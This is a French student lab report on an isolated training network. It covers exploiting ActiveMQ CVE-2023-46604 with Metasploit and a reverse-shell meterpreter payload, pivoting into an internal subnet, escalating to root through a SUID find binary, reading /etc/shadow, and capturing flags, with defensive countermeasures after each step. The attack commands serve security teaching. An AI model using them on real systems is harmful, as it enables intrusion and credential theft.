# TP6 — Exploitation, post-exploitation : entrer, pivoter, monter root

**Nom / identifiant :** Dubois, Augustin — matricule : `HE202570`
**Date :** 2026-12-13
**Labo :** cible locale isolée (réseaux Docker 172.23.0.0/24 exposé, 172.24.0.0/24 interne), VM Kali, Metasploit dans le conteneur `tp6-attack`.
**Scénario :** service ActiveMQ exposé → RCE → pivot → serveur interne SSH → escalade root → base de données + service de flag.

## Flags obtenus
- Base de données interne : `FLAG{deep_dive_db_access}`
- Service de flag interne : `FLAG{lateral_movement_success}`

---

## Mission 0 — Nommer le service exposé et sa version

- `nmap -sV -p 61616 172.23.0.10` → **Apache ActiveMQ OpenWire transport 5.17.3** (port hors top-1000).
- Console d'admin `http://localhost:28161/` (admin/admin) → Manage ActiveMQ broker → version 5.17.3 confirmée.
- `search activemq` dans Metasploit → module `exploit/multi/misc/apache_activemq_rce_cve_2023_46604` : son nom donne la CVE.
- **CVE-2023-46604** : RCE par désérialisation OpenWire (classe Spring chargeant un XML distant). **CVSS 10.0 Critical**. Au **catalogue KEV de la CISA** (activement exploitée), utilisée par des ransomwares.
- Captures : [captures](captures/mission0).

---

## Mission 1 — Obtenir une session sur le service exposé

- Module `apache_activemq_rce_cve_2023_46604`, `set RHOSTS 172.23.0.10`, `RPORT 61616`, `check` → vulnérable.
- Cible Linux (`set target 1`), payload `cmd/linux/http/x64/meterpreter/reverse_tcp` (le reverse_tcp simple est refusé), `LHOST 172.23.0.2`, `FETCH_SRVHOST 172.23.0.2`, `FETCH_SRVPORT 8888`.
- Mécanisme : ActiveMQ charge un XML malveillant (ClassPathXmlApplicationContext), télécharge le payload via HTTP (stager fetch), une session Meterpreter revient.
- Résultat : `getuid` = **root**, `sysinfo` = machine `activemq` (Debian 11.4).
- Captures :[captures](captures/mission1).
- Défense : patch management, ne pas exposer 61616, WAF en amont.

---

## Mission 2 — Router le réseau interne et le scanner (pivot)

- La machine ActiveMQ est **dual-homed** (pied dans 172.23 et 172.24). Depuis le conteneur, 172.24.0.x est injoignable (segmentation).
- `run autoroute -s 172.24.0.0/24` → route ajoutée via Session 1.
- `auxiliary/scanner/portscan/tcp`, `RHOSTS 172.24.0.4-172.24.0.6` → **172.24.0.4:80**, **172.24.0.5:3306**, **172.24.0.6:8080** ouverts.
- Le scan passe **par la session** (pivot) ; un scan direct depuis le conteneur ne joint pas ces adresses.
- Moyens de pivot Metasploit : **autoroute/route** (modules MSF only), **socks** (outils externes), **portfwd** (un port précis).
- Captures : [captures](captures/mission2).
- Défense : network segmentation, deny-by-default entre zones, bastion dédié.

---

## Mission 3 — Entrer sur le serveur interne et énumérer les droits

- `auxiliary/scanner/ssh/ssh_login`, `RHOSTS 172.24.0.3`, `jump` / `jump3r!` (creds fournis, simulant un vol en amont) → session shell ouverte.
- `id` → uid=1000(jump) ; `find / -perm -4000 2>/dev/null` → liste SUID.
- Binaire anormal repéré : **`/usr/bin/find`** avec le bit SUID root (les autres — passwd, su, mount… — sont normaux).
- Captures : [captures](captures/mission3).
- Défense : creds forts + MFA, restriction par IP, fail2ban.

---

## Mission 4 — Devenir root avec le SUID, puis lire la base

- GTFOBins (entrée `find`, section SUID) : `find . -exec /bin/sh -p \; -quit` → shell root (`-p` garde les privilèges).
- `id` → **euid=0(root)** ; `head -n 1 /etc/shadow` → `root:*:...` (preuve de lecture root).
- Base interne : `auxiliary/admin/mysql/mysql_sql`, `172.24.0.5`, `root` / `int3rnal`, `select * from corpdb.secrets` → **FLAG{deep_dive_db_access}**.
- Captures : [captures](captures/mission4).
- Défense : least privilege, audit des SUID, no_new_privs.

---

## Mission 5 — Prendre le flag du service de flag depuis le serveur interne

- Le service 172.24.0.6:8080 n'est pas joignable depuis le conteneur, mais l'est depuis le serveur interne (où on est root).
- `/bin/sh` étant dash (pas de /dev/tcp), on lance `bash -p`, puis : `exec 3<>/dev/tcp/172.24.0.6/8080; cat <&3` → **FLAG{lateral_movement_success}**.
- Captures : [captures](captures/mission5).

---

## Mission 6 — Défense par étape

| Marche | Parade (anglais) | Risque résiduel |
|---|---|---|
| Service exposé (ActiveMQ RCE) | Patch management + non-exposition de 61616 + WAF en amont | 0-day sur le même service ; délai d'application du patch |
| Pivot vers l'interne | Network segmentation + deny-by-default + bastion dédié | Machine dual-homed reste un pont ; règle firewall mal écrite |
| SSH interne (mot de passe faible) | Strong credentials + MFA + restriction IP + fail2ban | Vol de creds/phishing contourne un MDP fort sans MFA ; MFA fatigue |
| Escalade root (SUID find) | Least privilege + audit des SUID + no_new_privs | Autres vecteurs (exploit noyau, sudo mal configuré, autre SUID) |
